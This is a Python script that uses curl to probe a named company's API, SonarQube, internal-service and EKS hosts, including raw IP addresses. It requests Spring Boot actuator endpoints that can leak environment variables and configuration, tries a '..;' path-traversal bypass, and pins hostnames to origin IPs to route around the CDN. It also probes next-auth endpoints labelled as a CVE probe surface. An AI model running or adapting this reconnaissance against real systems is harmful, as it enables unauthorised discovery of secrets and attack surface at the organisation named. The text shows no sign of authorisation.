#!/usr/bin/env python3
import subprocess, json, sys
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
OUT = []

def curl(url, extra=None, timeout=12):
    cmd = ["curl","-sk","--http1.1","-m",str(timeout),"-o","/tmp/.pb","-w","%{http_code}|%{size_download}|%{content_type}",
           "-H","User-Agent: "+UA]
    if extra: cmd += extra
    cmd.append(url)
    try:
        r = subprocess.run(cmd, capture_output=True, timeout=timeout+8)
        meta = r.stdout.decode(errors="replace").strip()
    except Exception as e:
        meta = "TIMEOUT|0|"+str(e)
    body = ""
    try:
        body = open("/tmp/.pb","rb").read(400).decode("utf-8","replace").replace("\n"," ")
    except Exception:
        pass
    return meta, body

def line(tag, path, meta, body):
    s = "%s|%s|%s|%s" % (tag, path, meta, body[:300])
    OUT.append(s); print(s, flush=True)

paths = ["/actuator","/actuator/health","/actuator/env","/actuator/configprops","/actuator/mappings",
         "/actuator/beans","/actuator/info","/actuator/metrics","/v3/api-docs","/swagger-ui/index.html",
         "/api/v2/mobile-config","/api/v2/..;/actuator/env"]
for host in ["consumer-api.circle.com","tokenizer-api.circle.com"]:
    for p in paths:
        m,b = curl("https://%s%s" % (host,p), ["-H","X-App-Id: angularjs"])
        line(host,p,m,b)

# ops prod ingress (non-CF)
for ip in ["3.212.0.93","44.217.108.0"]:
    for h,p in [("sonarqube.circle.com","/api/server/version"),("sonarqube.circle.com","/api/system/status"),
                ("sonarqube.circle.com","/api/authentication/validate"),("sonarqube.circle.com","/api/projects/search?ps=5"),
                ("microvm.circle.com","/api/auth/providers"),("microvm.circle.com","/api/v1/"),
                ("chatai.circle.com","/")]:
        m,b = curl("https://%s%s" % (h,p), ["--resolve","%s:443:%s" % (h,ip)])
        line("%s@%s" % (h,ip), p, m, b)

# app.circle.com next-auth CVE probe surface
for p in ["/api/auth/providers","/api/auth/csrf","/api/auth/callback/okta?code=x&state=y","/en/"]:
    m,b = curl("https://app.circle.com"+p)
    line("app.circle.com",p,m,b)

# EKS apiserver version
for p in ["/version","/.well-known/openid-configuration"]:
    m,b = curl("https://35.167.216.105"+p)
    line("eks-35.167.216.105",p,m,b)

print("=== DONE %d lines ===" % len(OUT), flush=True)
